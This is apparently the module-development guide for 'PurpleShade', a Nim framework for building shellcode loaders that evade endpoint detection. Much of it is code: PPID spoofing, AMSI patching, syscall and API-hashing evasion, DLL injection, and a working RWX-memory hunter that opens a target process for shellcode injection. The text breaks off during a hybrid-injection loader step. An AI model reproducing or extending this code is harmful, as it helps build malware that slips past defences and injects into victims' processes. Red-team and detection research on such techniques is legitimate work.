# Module Development Guide

This guide explains how to write new modules, add features, and maintain the modular architecture of PurpleShade.

## Table of Contents

1. [Creating a New Module](#creating-a-new-module)
2. [Adding a New Feature](#adding-a-new-feature)
3. [Module Structure Best Practices](#module-structure-best-practices)
4. [Conditional Compilation](#conditional-compilation)
5. [Dependency Management](#dependency-management)
6. [Testing Your Module](#testing-your-module)
7. [Integration Checklist](#integration-checklist)
8. [Examples](#examples)

---

## Creating a New Module

### Step 1: Choose the Right Directory

Modules are organized by functionality:

- **`core/`** - Core types and constants (always included)
- **`syscalls/`** - System call implementations
- **`injection/`** - Injection techniques
- **`evasion/`** - Evasion and anti-analysis techniques
- **`crypto/`** - Encryption and encoding
- **`loader/`** - Payload execution logic
- **`builder/`** - Build system and CLI
- **`entry/`** - Entry points and exports

### Step 2: Create the Module File

```bash
# Example: Adding a new evasion technique
touch evasion/ppid_spoofing.nim
```

### Step 3: Add Module Header

Every module should start with a descriptive comment:

```nim
##[
  PPID Spoofing - Parent Process ID Spoofing

  Spoofs the parent process ID to make the payload appear as
  a child of a legitimate Windows process (explorer.exe, svchost.exe, etc.)

  Technique:
  1. Open handle to target parent process
  2. Initialize STARTUPINFOEX with PROC_THREAD_ATTRIBUTE_PARENT_PROCESS
  3. Spawn process with spoofed PPID

  Conditional: Only compiled when USE_PPID_SPOOFING is true
]##
```

### Step 4: Wrap in Conditional Compilation

All optional features must be wrapped in `when` blocks:

```nim
# Define the flag in core/constants.nim first
# const USE_PPID_SPOOFING = defined(ppidSpoof)

when USE_PPID_SPOOFING:
  # All your code goes here

  proc spoofPPID(targetPID: DWORD): bool =
    # Implementation
    return true
```

### Step 5: Add to Build Order

Edit `purpleshade.nim` and add your module in the correct position:

```nim
# In purpleshade.nim

include "evasion/all_evasion.nim"
include "evasion/ppid_spoofing.nim"  # ← Add here
include "crypto/all_crypto.nim"
```

**Important:** Respect dependency order! (See [Dependency Management](#dependency-management))

### Step 6: Add to Single-File Generator

Edit `generate_single.py` and add your module:

```python
# In generate_single.py

MODULES = [
    "core/types.nim",
    "core/constants.nim",
    # ...
    "evasion/all_evasion.nim",
    "evasion/ppid_spoofing.nim",  # ← Add here (same order as purpleshade.nim)
    "crypto/all_crypto.nim",
    # ...
]
```

### Step 7: Regenerate and Test

```bash
# Regenerate single file
python generate_single.py

# Compile builder
nim c -d:release purpleshade.nim

# Test your feature
./purpleshade_builder.exe build -i calc.bin -o test.exe --ppid-spoof --debug
```

---

## Adding a New Feature

### 1. Define the Feature Flag

**File:** `core/constants.nim`

```nim
# Add your flag to the appropriate section
const USE_PPID_SPOOFING = defined(ppidSpoof)
```

**Naming Convention:**
- Flag name: `USE_<FEATURE>` (uppercase, underscores)
- CLI flag: `--kebab-case` (lowercase, hyphens)
- Define symbol: `camelCase` or `flatcase`

**Examples:**
```nim
const USE_INDIRECT_SYSCALLS = defined(indirectSyscalls)  # --indirect-syscalls
const USE_CARO_KANN = defined(caroKann)                  # --caro-kann
const USE_PPID_SPOOFING = defined(ppidSpoof)             # --ppid-spoof
```

### 2. Implement the Feature

Create procedures wrapped in the feature flag:

```nim
when USE_PPID_SPOOFING:
  import winim/lean  # Import only if needed

  type
    PPIDConfig = object
      targetPID: DWORD
      processName: string

  proc findTargetProcess(name: string): DWORD =
    # Implementation
    return 0

  proc spoofPPID(config: PPIDConfig): bool =
    # Main implementation
    when defined(DEBUG_MODE):
      echo &"[*] Spoofing PPID to: {config.targetPID}"

    # Your code here
    return true
```

### 3. Integrate with Loader

**File:** `loader/execution.nim`

Add your feature to the execution flow:

```nim
proc executePayload() =
  when defined(DEBUG_MODE):
    echo "[*] PurpleShade Loader - " & WATERMARK

  # Initialize evasions
  when USE_AMSI_BYPASS:
    discard patchAmsi()

  when USE_PPID_SPOOFING:  # ← Add here
    let config = PPIDConfig(
      targetPID: static: PPID_TARGET,
      processName: "explorer.exe"
    )
    discard spoofPPID(config)

  # Continue execution...
```

### 4. Add CLI Option

**File:** `builder/all_builder.nim`

Add parsing for your CLI flag:

```nim
proc parseCLI(): Config =
  var config = Config(...)

  for arg in commandLineParams():
    case arg
    of "--ppid-spoof":  # ← Add your flag
      config.usePPIDSpoofing = true
    of "--ppid-target":
      i.inc
      config.ppidTarget = paramStr(i)
    # ... other flags

  return config
```

Add to build flags:

```nim
proc buildPayload(config: Config) =
  var compileFlags = "-d:LOADER -d:release"

  # Add feature flags
  if config.usePPIDSpoofing:
    compileFlags.add(" -d:ppidSpoof")
    if config.ppidTarget != "":
      compileFlags.add(&" -d:PPID_TARGET=\"{config.ppidTarget}\"")

  # Compile...
```

Add to help text:

```nim
proc printHelp() =
  echo """
PurpleShade - Single-File EDR Evasion Framework

Enable Features:
  --ppid-spoof              Enable PPID spoofing
  --ppid-target PID         Target parent process ID (default: auto-detect explorer.exe)
"""
```

### 5. Document Your Feature

Add to `README.md`:

```markdown
### Evasion Techniques

- **PPID Spoofing** - Parent process ID spoofing for process tree evasion
  ```bash
  ./purpleshade_builder.exe build -i beacon.bin -o payload.exe --ppid-spoof
  ```
```

---

## Module Structure Best Practices

### File Organization

**Good:**
```nim
##[
  Module: Process Hollowing
  Description: Process hollowing injection technique
  Dependencies: syscalls, process_types
]##

# Imports (only if needed by THIS module)
import winim/lean

# Types (specific to this module)
when USE_PROCESS_HOLLOWING:
  type
    HollowingContext = object
      targetProcess: string
      suspended: bool

  # Private helpers (not exported)
  proc unmapSection(hProcess: HANDLE): bool =
    # Implementation
    return true

  # Public API (called by loader)
  proc processHollowing*(shellcode: seq[byte], target: string): bool =
    # Main implementation
    return true
```

**Bad:**
```nim
# NO HEADER

import winim/lean  # Always imported even if not used
import std/strutils
import nimcrypto

# No conditional compilation - always included!
proc processHollowing(shellcode: seq[byte]): bool =
  # ...
```

### Naming Conventions

**Procedures:**
- Public API: `camelCase*` (exported with `*`)
- Private helpers: `camelCase` (not exported)
- Prefix with verb: `executePayload`, `patchAmsi`, `resolveIndirectSyscalls`

**Types:**
- PascalCase: `SyscallInfo`, `PPIDConfig`, `HollowingContext`
- Suffix with purpose: `Config`, `Context`, `Info`, `Handle`

**Constants:**
- UPPER_SNAKE_CASE for compile-time: `USE_INDIRECT_SYSCALLS`
- camelCase for runtime: `watermark`, `targetDomain`

**Variables:**
- camelCase: `shellcode`, `targetPID`, `configFlags`

### Import Best Practices

**Only import what you need:**

```nim
when USE_PPID_SPOOFING:
  import winim/lean  # Windows API types
  import std/strutils  # String manipulation

  # Now use the imports
```

**Don't import in module scope if only one procedure needs it:**

```nim
when USE_ADVANCED_FEATURE:
  proc helperFunction(): bool =
    # Import here if only this proc needs it
    import std/times
    let now = getTime()
    return true
```

### Debug Output

Use conditional debug mode:

```nim
when USE_MY_FEATURE:
  proc myFeature(): bool =
    when defined(DEBUG_MODE):
      echo "[*] Starting my feature..."
      echo &"[+] Parameter: {someValue}"

    # Implementation

    when defined(DEBUG_MODE):
      echo "[+] My feature completed"

    return true
```

This ensures debug output is **completely removed** from non-debug builds.

---

## Conditional Compilation

### Understanding `when defined()`

Nim's `when` is evaluated at **compile-time**, not runtime:

```nim
# COMPILE-TIME CHECK
when USE_FEATURE:
  proc myFeature() = ...  # ← Only compiled if USE_FEATURE = true

# RUNTIME CHECK (don't use for optional features!)
if someVariable:
  myFeature()  # ← Always compiled, checked at runtime
```

### Feature Flag Patterns

**Pattern 1: Simple Feature Toggle**

```nim
# In core/constants.nim
const USE_AMSI_BYPASS = defined(amsiPatch)

# In evasion/all_evasion.nim
when USE_AMSI_BYPASS:
  proc patchAmsi(): bool =
    # Entire function excluded if not enabled
    return true
```

**Pattern 2: Mutually Exclusive Features**

```nim
# In core/constants.nim
const USE_AES_ENCRYPT = defined(aesEncrypt)
const USE_RC4_ENCRYPT = defined(rc4Encrypt)
const USE_XOR_ENCRYPT = defined(xorEncrypt)

# In crypto/all_crypto.nim
when USE_AES_ENCRYPT:
  proc decryptShellcode(data: seq[byte]): seq[byte] =
    return aesDecrypt(data)
elif USE_RC4_ENCRYPT:
  proc decryptShellcode(data: seq[byte]): seq[byte] =
    return rc4Decrypt(data)
elif USE_XOR_ENCRYPT:
  proc decryptShellcode(data: seq[byte]): seq[byte] =
    return xorDecrypt(data)
else:
  # No encryption - plain shellcode
  proc decryptShellcode(data: seq[byte]): seq[byte] =
    return data
```

**Pattern 3: Dependent Features**

```nim
# In core/constants.nim
const USE_CARO_KANN = defined(caroKann)
const USE_REMOTE_INJECTION = defined(injectProcess) or defined(spawnProcess)

# In injection/carokann_wth.nim
when USE_CARO_KANN:
  when USE_REMOTE_INJECTION:
    # Remote Caro-Kann injection
    proc caroKannRemote() = ...
  else:
    # Local Caro-Kann injection
    proc caroKannLocal() = ...
```

**Pattern 4: Dynamic Optimization**

```nim
# In syscalls/definitions.nim
when USE_INDIRECT_SYSCALLS or USE_DIRECT_SYSCALLS:
  proc initSyscalls() =
    echo "[*] Initializing syscalls..."

    # Always needed
    resolveSyscall("NtAllocateVirtualMemory")
    resolveSyscall("NtProtectVirtualMemory")

    # Only for local execution
    when not (defined(injectProcess) or defined(spawnProcess)):
      resolveSyscall("NtQueueApcThread")

    # Only for remote execution
    when defined(injectProcess) or defined(spawnProcess):
      resolveSyscall("NtWriteVirtualMemory")
      resolveSyscall("NtCreateThreadEx")
      resolveSyscall("NtOpenProcess")
```

---

## IAT Hashing Integration

**CRITICAL:** If your module uses `GetProcAddress` or `LoadLibrary`, you MUST add IAT hashing compatibility.

### Why This Matters

IAT hashing (`--iat-hashing` flag) resolves Windows APIs at runtime by hash instead of using static imports. This keeps the IAT clean and avoids detection by static analysis tools. Every module must support both modes:
- **Without IAT hashing:** Use normal `GetProcAddress`
- **With IAT hashing:** Use hash-based getters (`getSleep()`, `getVirtualAlloc()`, etc.)

### The Pattern

```nim
# CORRECT: Support both IAT hashing and normal imports
when defined(iatHashing):
  let sleepAddr = cast[pointer](getSleep())
  let protectAddr = cast[pointer](getVirtualProtect())
else:
  let sleepAddr = cast[pointer](GetProcAddress(GetModuleHandleA("kernel32.dll"), "Sleep"))
  let protectAddr = cast[pointer](GetProcAddress(GetModuleHandleA("kernel32.dll"), "VirtualProtect"))

# Use the resolved address
discard cast[SleepFunc](sleepAddr)(1000)
```

### Step-by-Step Integration

1. **Find all GetProcAddress/LoadLibrary calls** in your module:
   ```bash
   grep -n "GetProcAddress\|LoadLibrary" my_module.nim
   ```

2. **Check if the API has a getter** in `core/api_hashing/hash_init.nim`:
   - `getSleep()`, `getVirtualAlloc()`, `getVirtualProtect()`, `getCreateThread()`, etc.

3. **If getter exists**, wrap the call:
   ```nim
   when defined(iatHashing):
     let pFunc = cast[pointer](getSleep())
   else:
     let pFunc = cast[pointer](GetProcAddress(...))
   ```

4. **If getter doesn't exist**, add it:
   - Add hash constant to `core/api_hashing/hash_constants.nim`
   - Add function type to `core/api_hashing/hash_types.nim` (if needed)
   - Add initialization to `core/api_hashing/hash_init.nim`
   - Add getter function to `core/api_hashing/hash_init.nim`

### Available Getters

| Getter | API | DLL |
|--------|-----|-----|
| `getVirtualAlloc()` | VirtualAlloc | kernel32 |
| `getVirtualProtect()` | VirtualProtect | kernel32 |
| `getCreateThread()` | CreateThread | kernel32 |
| `getWaitForSingleObject()` | WaitForSingleObject | kernel32 |
| `getCloseHandle()` | CloseHandle | kernel32 |
| `getSleep()` | Sleep | kernel32 |
| `getCreateFiber()` | CreateFiber | kernel32 |
| `getConvertThreadToFiber()` | ConvertThreadToFiber | kernel32 |
| `getSwitchToFiber()` | SwitchToFiber | kernel32 |
| `getDeleteFiber()` | DeleteFiber | kernel32 |
| `getNtQueryInformationProcess()` | NtQueryInformationProcess | ntdll |
| `getAmsiScanBuffer()` | AmsiScanBuffer | amsi |
| `getEtwEventWrite()` | EtwEventWrite | ntdll |

See `IAT_HASHING.md` for complete documentation.

### Testing IAT Hashing Compatibility

```bash
# Test WITHOUT IAT hashing (should work)
./purpleshade_builder.exe build -i calc.bin -o test1.exe --my-feature

# Test WITH IAT hashing (should also work)
./purpleshade_builder.exe build -i calc.bin -o test2.exe --my-feature --iat-hashing

# Both payloads should execute correctly
```

---

## Dependency Management

### Understanding Dependencies

Modules can depend on:
1. **Types** - Defined in `core/types.nim` or other modules
2. **Constants** - Defined in `core/constants.nim`
3. **Procedures** - Defined in other modules
4. **External libraries** - `winim`, `nimcrypto`, stdlib

### Dependency Order Rules

**Rule 1: Types before usage**

```nim
# CORRECT
include "core/types.nim"          # Defines SyscallInfo
include "syscalls/definitions.nim" # Uses SyscallInfo

# WRONG - Will fail!
include "syscalls/definitions.nim" # Uses SyscallInfo (not defined yet!)
include "core/types.nim"          # Defines SyscallInfo (too late!)
```

**Rule 2: Constants before conditional compilation**

```nim
# CORRECT
include "core/constants.nim"      # Defines USE_INDIRECT_SYSCALLS
include "syscalls/definitions.nim" # Uses USE_INDIRECT_SYSCALLS

# WRONG - Will fail!
include "syscalls/definitions.nim" # when USE_INDIRECT_SYSCALLS (undefined!)
include "core/constants.nim"      # Defines USE_INDIRECT_SYSCALLS (too late!)
```

**Rule 3: Dependencies before dependents**

```nim
# CORRECT
include "syscalls/definitions.nim"    # Provides NtAllocateVirtualMemory()
include "injection/process_hollowing.nim" # Calls NtAllocateVirtualMemory()

# WRONG - Will fail!
include "injection/process_hollowing.nim" # Calls NtAllocateVirtualMemory() (undefined!)
include "syscalls/definitions.nim"    # Provides NtAllocateVirtualMemory() (too late!)
```

### Dependency Graph

Current module dependencies:

```
evasion/string_encrypt.nim  (no dependencies - MUST be first, uses defined(stringEncrypt) directly)
  ↓
core/types.nim  (no dependencies)
  ↓
core/constants.nim  (depends on: types)
  ↓
injection/process_types.nim  (depends on: types, constants)
  ↓
syscalls/definitions.nim  (depends on: types, constants)
  ↓
syscalls/exception_dispatcher.nim  (depends on: syscalls)
  ↓
injection/callbacks.nim  (depends on: syscalls [if enabled], constants)
  ↓
injection/threadless.nim  (depends on: syscalls, constants)
  ↓
evasion/all_evasion.nim  (depends on: syscalls [if enabled], constants)
  ↓
crypto/all_crypto.nim  (depends on: constants)
  ↓
injection/process_hollowing.nim  (depends on: syscalls, process_types, crypto, constants)
injection/transacted_hollowing.nim  (depends on: syscalls, process_types, constants)
injection/module_stomping.nim  (depends on: syscalls, process_types, crypto, constants)
injection/fibers.nim  (depends on: syscalls, crypto, constants)
injection/carokann_wth.nim  (depends on: syscalls, process_types, constants)
injection/rwx_hunter.nim  (depends on: syscalls, process_types, constants)
  ↓
loader/execution.nim  (depends on: ALL above)
  ↓
builder/all_builder.nim  (depends on: types, constants)
  ↓
entry/dll_exports.nim  (depends on: loader)
entry/main.nim  (depends on: loader, builder)
```

### Checking Dependencies

Before adding `include "my_module.nim"`, ask:

1. **What types does my module use?**
   - Example: `SyscallInfo`, `HANDLE`, `NTSTATUS`
   - Include AFTER modules that define those types

2. **What constants does my module check?**
   - Example: `USE_INDIRECT_SYSCALLS`, `USE_CARO_KANN`
   - Include AFTER `core/constants.nim`

3. **What procedures does my module call?**
   - Example: `NtAllocateVirtualMemory()`, `patchAmsi()`
   - Include AFTER modules that define those procedures

---

## Testing Your Module

### Step 1: Unit Testing (Isolated)

Create a test file:

```nim
# test_ppid_spoofing.nim
include "core/types.nim"
include "core/constants.nim"
include "evasion/ppid_spoofing.nim"

when isMainModule:
  # Test your module in isolation
  when USE_PPID_SPOOFING:
    let result = spoofPPID(PPIDConfig(
      targetPID: 1234,
      processName: "explorer.exe"
    ))
    echo &"Test result: {result}"
```

Compile and run:

```bash
nim c -d:ppidSpoof test_ppid_spoofing.nim
./test_ppid_spoofing.exe
```

### Step 2: Integration Testing (With Builder)

```bash
# 1. Regenerate single file
python generate_single.py

# 2. Compile builder with your changes
nim c -d:release purpleshade.nim

# 3. Build test payload
./purpleshade_builder.exe build -i calc.bin -o test.exe --ppid-spoof --debug

# 4. Check output
# [*] PurpleShade Builder
# [+] Loaded shellcode: 276 bytes
# ...
# [+] Payload created: test.exe
# Features enabled:
#   PPID Spoofing: true

# 5. Run payload
./test.exe

# Expected output (with --debug):
# [*] Spoofing PPID to: 1234
# [+] PPID spoofed successfully
# [*] Executing shellcode...
```

### Step 3: Verify Conditional Compilation

Build **without** your feature and verify it's excluded:

```bash
# Build without PPID spoofing
./purpleshade_builder.exe build -i calc.bin -o test_no_ppid.exe --debug

# Check binary size (should be smaller)
ls -lh test.exe test_no_ppid.exe

# Check strings (your feature code should not appear)
strings test_no_ppid.exe | grep "spoofPPID"
# (should return nothing)
```

### Step 4: Test All Combinations

If your feature interacts with others, test combinations:

```bash
# PPID + Indirect Syscalls
./purpleshade_builder.exe build -i calc.bin -o test1.exe --ppid-spoof --indirect-syscalls

# PPID + Caro-Kann
./purpleshade_builder.exe build -i calc.bin -o test2.exe --ppid-spoof --caro-kann

# PPID + Remote Injection
./purpleshade_builder.exe build -i calc.bin -o test3.exe --ppid-spoof --inject-process notepad.exe
```

---

## Integration Checklist

Use this checklist when adding a new module:

### Planning Phase

- [ ] Feature is well-defined and scoped
- [ ] Dependencies are identified
- [ ] Conflicts with existing features are understood
- [ ] Naming convention decided (CLI flag, define symbol, constant name)

### Implementation Phase

- [ ] Feature flag added to `core/constants.nim`
- [ ] Module file created in appropriate directory
- [ ] Module wrapped in `when USE_MY_FEATURE:` block
- [ ] Debug output wrapped in `when defined(DEBUG_MODE):` blocks
- [ ] Module added to `purpleshade.nim` in correct order
- [ ] Module added to `generate_single.py` in same order
- [ ] CLI flag added to `builder/all_builder.nim` (parsing + build flags + help)
- [ ] Feature integrated into `loader/execution.nim`
- [ ] **IAT Hashing compatibility added** (see [IAT Hashing Integration](#iat-hashing-integration))

### Testing Phase

- [ ] Unit test passes (module compiles in isolation)
- [ ] Integration test passes (payload builds with feature)
- [ ] Feature works when enabled
- [ ] Feature excluded when disabled (verified with strings/size)
- [ ] Combinations with other features tested
- [ ] Debug output correct (when --debug enabled)
- [ ] No debug output in release builds

### Documentation Phase

- [ ] Module header comment added (description, technique, dependencies)
- [ ] README.md updated with usage example
- [ ] STRUCTURE.md updated if architecture changed
- [ ] Comments added to complex code sections

### Final Verification

- [ ] `python generate_single.py` runs without errors
- [ ] `nim c -d:release purpleshade.nim` compiles without warnings
- [ ] Payload builds and executes correctly
- [ ] Feature works on target platform (Windows 10/11)
- [ ] Code follows existing style and conventions

---

## Examples

### Example 1: Simple Evasion Technique

**Goal:** Add sleep obfuscation that uses irregular sleep intervals

**Step 1: Add flag**

```nim
# In core/constants.nim
const USE_SLEEP_OBFUSCATION = defined(sleepObfuscate)
```

**Step 2: Create module**

```nim
# evasion/sleep_obfuscation.nim
##[
  Sleep Obfuscation - Irregular sleep intervals to evade sandbox time checks
]##

when USE_SLEEP_OBFUSCATION:
  import std/random
  import winim/lean

  proc obfuscatedSleep(minMs: int, maxMs: int) =
    when defined(DEBUG_MODE):
      echo &"[*] Obfuscated sleep: {minMs}-{maxMs}ms"

    randomize()
    let sleepTime = rand(minMs..maxMs)

    when defined(DEBUG_MODE):
      echo &"[*] Sleeping for {sleepTime}ms"

    Sleep(sleepTime.DWORD)
```

**Step 3: Integrate**

```nim
# In loader/execution.nim
proc executePayload() =
  # Before execution
  when USE_SLEEP_OBFUSCATION:
    obfuscatedSleep(3000, 8000)  # Random sleep 3-8 seconds

  # Continue...
```

**Step 4: Add CLI**

```nim
# In builder/all_builder.nim
of "--sleep-obfuscate":
  config.useSleepObfuscation = true

# In buildPayload()
if config.useSleepObfuscation:
  compileFlags.add(" -d:sleepObfuscate")
```

### Example 2: Injection Technique

**Goal:** Add DLL injection technique

**Step 1: Add flag**

```nim
# In core/constants.nim
const USE_DLL_INJECTION = defined(dllInject)
```

**Step 2: Create module**

```nim
# injection/dll_injection.nim
##[
  DLL Injection - Classic DLL injection via LoadLibrary

  Dependencies: syscalls (for NtCreateRemoteThread if enabled)
]##

when USE_DLL_INJECTION:
  import winim/lean
  import std/strformat

  proc injectDLL*(targetPID: DWORD, dllPath: string): bool =
    when defined(DEBUG_MODE):
      echo &"[*] Injecting DLL: {dllPath} into PID: {targetPID}"

    # Open target process
    let hProcess = OpenProcess(
      PROCESS_ALL_ACCESS,
      FALSE,
      targetPID
    )

    if hProcess == 0:
      when defined(DEBUG_MODE):
        echo "[!] Failed to open process"
      return false

    # Allocate memory
    when USE_INDIRECT_SYSCALLS or USE_DIRECT_SYSCALLS:
      # Use syscalls
      var baseAddr: PVOID = nil
      var size: SIZE_T = dllPath.len + 1
      discard NtAllocateVirtualMemory(hProcess, addr baseAddr, 0, addr size, MEM_COMMIT, PAGE_READWRITE)
    else:
      # Use WinAPI
      let baseAddr = VirtualAllocEx(hProcess, nil, dllPath.len + 1, MEM_COMMIT, PAGE_READWRITE)

    # Write DLL path
    # Create remote thread with LoadLibrary
    # ...

    return true
```

**Step 3: Integrate into loader**

```nim
# In loader/execution.nim
when USE_DLL_INJECTION:
  const DLL_PATH = static: DLL_INJECT_PATH
  const TARGET_PID = static: DLL_INJECT_PID

  if not injectDLL(TARGET_PID, DLL_PATH):
    when defined(DEBUG_MODE):
      echo "[!] DLL injection failed"
    quit(1)
```

### Example 3: RWX Memory Hunting (Stealth Injection)

**Goal:** Find and inject into existing RWX memory regions instead of creating new RWX allocations

**Challenge:** Support three execution modes (indirect syscalls, direct syscalls, WinAPI fallback)

**Step 1: Add flags and constants**

```nim
# In core/constants.nim
const USE_RWX_HUNT = defined(rwxHunt)  # RWX hunting feature flag

# In core/types.nim
const RWX_TARGET_PROCESS {.strdefine.} = "OneDrive.exe"  # Default target process
```

**Step 2: Add required syscall**

```nim
# In syscalls/definitions.nim

# Update PROCESSENTRY32 availability (RWX hunting also needs it)
when INJECT_PROCESS_NAME != "" or USE_RWX_HUNT:
  const TH32CS_SNAPPROCESS = 0x00000002
  type PROCESSENTRY32* {.pure, final.} = object
    dwSize*: DWORD
    cntUsage*: DWORD
    th32ProcessID*: DWORD
    th32DefaultHeapID*: ptr ULONG
    th32ModuleID*: DWORD
    cntThreads*: DWORD
    th32ParentProcessID*: DWORD
    pcPriClassBase*: LONG
    dwFlags*: DWORD
    szExeFile*: array[MAX_PATH, WCHAR]

# Add memory information structure
type MEMORY_BASIC_INFORMATION* = object
  BaseAddress*: PVOID
  AllocationBase*: PVOID
  AllocationProtect*: ULONG
  RegionSize*: SIZE_T
  State*: ULONG
  Protect*: ULONG
  Type*: ULONG

# Add NtQueryVirtualMemory with three-mode support
proc NtQueryVirtualMemory(
    ProcessHandle: HANDLE,
    BaseAddress: PVOID,
    MemoryInformationClass: DWORD,
    MemoryInformation: PVOID,
    MemoryInformationLength: SIZE_T,
    ReturnLength: ptr SIZE_T
): NTSTATUS =
  if not syscallTable.hasKey("NtQueryVirtualMemory"):
    return 0xC0000001'i32
  let info = syscallTable["NtQueryVirtualMemory"]

  when USE_INDIRECT_SYSCALLS:
    return doSyscall(info.ssn, info.address, cast[uint64](ProcessHandle),
                     cast[uint64](BaseAddress), cast[uint64](MemoryInformationClass),
                     cast[uint64](MemoryInformation), cast[uint64](MemoryInformationLength),
                     cast[uint64](ReturnLength))
  elif USE_DIRECT_SYSCALLS:
    return syscall6(info.ssn, cast[uint64](ProcessHandle), cast[uint64](BaseAddress),
                    cast[uint64](MemoryInformationClass), cast[uint64](MemoryInformation),
                    cast[uint64](MemoryInformationLength), cast[uint64](ReturnLength))
  else:
    # WinAPI fallback
    let size = VirtualQueryEx(ProcessHandle, cast[LPCVOID](BaseAddress),
                               cast[PMEMORY_BASIC_INFORMATION](MemoryInformation),
                               MemoryInformationLength)
    if size == 0:
      return 0xC0000001'i32
    return 0

# Initialize NtQueryVirtualMemory syscall
when USE_INDIRECT_SYSCALLS or USE_DIRECT_SYSCALLS:
  when USE_RWX_HUNT:
    resolveSyscall("NtQueryVirtualMemory")

  # Also update NtOpenProcess initialization
  when SPAWN_PROCESS_PATH != "" or INJECT_PROCESS_NAME != "" or
       USE_PROCESS_HOLLOWING or USE_RWX_HUNT:
    resolveSyscall("NtOpenProcess")
```

**Step 3: Create rwx_hunter.nim module**

```nim
# injection/rwx_hunter.nim
##[
  RWX Memory Hunting - Stealth Injection

  Finds existing RWX memory regions in target processes instead of
  creating new RWX allocations (evades EDR monitoring).

  Strategy:
   1. Find target process by name (targeted - no full enumeration)
   2. Scan memory for committed RWX regions
   3. Return first region >= min_size (stops immediately)
   4. Compatible with --indirect-syscalls, --direct-syscalls, and WinAPI

  Dependencies: syscalls/definitions.nim (NtQueryVirtualMemory, NtOpenProcess)
]##

when defined(LOADER):
  when USE_RWX_HUNT:
    # Memory protection constants (ULONG type to match MEMORY_BASIC_INFORMATION)
    const
      MEM_COMMIT: ULONG = 0x1000
      PAGE_EXECUTE_READWRITE: ULONG = 0x40
      PROCESS_VM_WRITE: DWORD = 0x0020
      PROCESS_VM_OPERATION: DWORD = 0x0008
      PROCESS_VM_READ: DWORD = 0x0010
      PROCESS_QUERY_INFORMATION: DWORD = 0x0400
      PROCESS_CREATE_THREAD: DWORD = 0x0002

    # Find process by name (targeted - stops at first match)
    proc findProcessByName(targetName: string): DWORD =
      var pe32: PROCESSENTRY32
      pe32.dwSize = cast[DWORD](sizeof(PROCESSENTRY32))

      let hSnapshot = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0)
      if hSnapshot == cast[HANDLE](-1):
        when defined(VERBOSE):
          echo "[!] CreateToolhelp32Snapshot failed"
        return 0

      if Process32First(hSnapshot, addr pe32) != 0:
        while true:
          let procName = ($cast[cstring](addr pe32.szExeFile)).toLowerAscii()
          if procName == targetName.toLowerAscii():
            CloseHandle(hSnapshot)
            return pe32.th32ProcessID

          if Process32Next(hSnapshot, addr pe32) == 0:
            break

      CloseHandle(hSnapshot)
      return 0

    # Scan process memory for RWX regions (stops at first match)
    proc findRwxRegion*(hProcess: HANDLE, minSize: SIZE_T): (PVOID, SIZE_T) =
      var address: uint64 = 0
      var mbi: MEMORY_BASIC_INFORMATION

      when defined(VERBOSE):
        echo &"[*] Scanning for RWX region >= {minSize} bytes..."

      # Scan memory regions
      while address < 0x7FFFFFFFFFFF'u64:  # Max user-mode address
        # Query memory with syscall or WinAPI fallback
        when USE_INDIRECT_SYSCALLS or USE_DIRECT_SYSCALLS:
          var retLen: SIZE_T
          let status = NtQueryVirtualMemory(
            hProcess,
            cast[PVOID](address),
            0,  # MemoryBasicInformation
            addr mbi,
            cast[SIZE_T](sizeof(MEMORY_BASIC_INFORMATION)),
            addr retLen
          )

          if status != 0 or mbi.RegionSize == 0:
            break
        else:
          # WinAPI fallback
          let size = VirtualQueryEx(hProcess, cast[LPCVOID](address),
                                     addr mbi, sizeof(MEMORY_BASIC_INFORMATION))
          if size == 0 or mbi.RegionSize == 0:
            break

        # Check for committed RWX region with sufficient size
        if mbi.State == MEM_COMMIT and
           mbi.Protect == PAGE_EXECUTE_READWRITE and
           mbi.RegionSize >= minSize and
           mbi.BaseAddress != nil:

          when defined(VERBOSE):
            echo &"[+] Found RWX region: 0x{cast[uint64](mbi.BaseAddress):016X} ({mbi.RegionSize} bytes)"

          return (mbi.BaseAddress, mbi.RegionSize)

        # Move to next region (explicit cast for type safety)
        address = cast[uint64](mbi.BaseAddress) + cast[uint64](mbi.RegionSize)
        if address == 0:
          break

      return (nil, 0)

    # Complete workflow: find process, open it, scan for RWX
    proc huntRwxTarget*(targetProcess: string, minSize: SIZE_T): (HANDLE, PVOID, SIZE_T) =
      when defined(VERBOSE):
        echo &"[*] RWX hunting target: {targetProcess}"

      # Find process by name
      let pid = findProcessByName(targetProcess)
      if pid == 0:
        when defined(VERBOSE):
          echo &"[!] Process not found: {targetProcess}"
        return (0, nil, 0)

      when defined(VERBOSE):
        echo &"[+] Found {targetProcess} (PID: {pid})"

      # Open process with required access (including thread creation)
      let desiredAccess = PROCESS_VM_WRITE or PROCESS_VM_OPERATION or
                         PROCESS_QUERY_INFORMATION or PROCESS_VM_READ or PROCESS_CREATE_THREAD

      var hProcess: HANDLE = 0

      # Use syscall or WinAPI fallback
      when USE_INDIRECT_SYSCALLS or USE_DIRECT_SYSCALLS:
        var oa: OBJECT_ATTRIBUTES
        oa.Length = cast[ULONG](sizeof(OBJECT_ATTRIBUTES))
        oa.RootDirectory = 0
        oa.ObjectName = nil
        oa.Attributes = 0
        oa.SecurityDescriptor = nil
        oa.SecurityQualityOfService = nil

        var cid: CLIENT_ID
        cid.UniqueProcess = cast[HANDLE](pid)
        cid.UniqueThread = 0

        let status = NtOpenProcess(addr hProcess, desiredAccess, addr oa, addr cid)
        if status != 0 or hProcess == 0:
          when defined(VERBOSE):
            echo &"[!] NtOpenProcess failed: 0x{status:08X}"
          return (0, nil, 0)
      else:
        # WinAPI fallback
        hProcess = OpenProcess(desiredAccess, FALSE, pid)
        if hProcess == 0:
          when defined(VERBOSE):
            echo &"[!] OpenProcess failed: {GetLastError()}"
          return (0, nil, 0)

      # Scan for RWX region
      let (rwxAddr, rwxSize) = findRwxRegion(hProcess, minSize)

      if rwxAddr == nil:
        when defined(VERBOSE):
          echo &"[!] No suitable RWX region found in {targetProcess}"
        CloseHandle(hProcess)
        return (0, nil, 0)

      return (hProcess, rwxAddr, rwxSize)
```

**Step 4: Integrate into loader (two modes)**

```nim
# In loader/execution.nim

# Mode 1: RWX + Caro-Kann Hybrid (stub in RWX, encrypted payload in RW)
elif USE_RWX_HUNT and USE_CARO_KANN:
  when defined(VERBOSE):
    echo "[*] Using RWX Hunting + Caro-Kann hybrid injection"
    echo &"[*] Target: {RWX_TARGET_PROCESS}"

  # Generate XOR key and encrypt payload
  var xorKey: uint32 = cast[uint32](rand(high(int)))
  var encryptedShellcode = xorEncrypt(shellcode, xorKey)

  # Load Caro-Kann stub (~1.5KB)
  var stub = loadCaroKannStub()

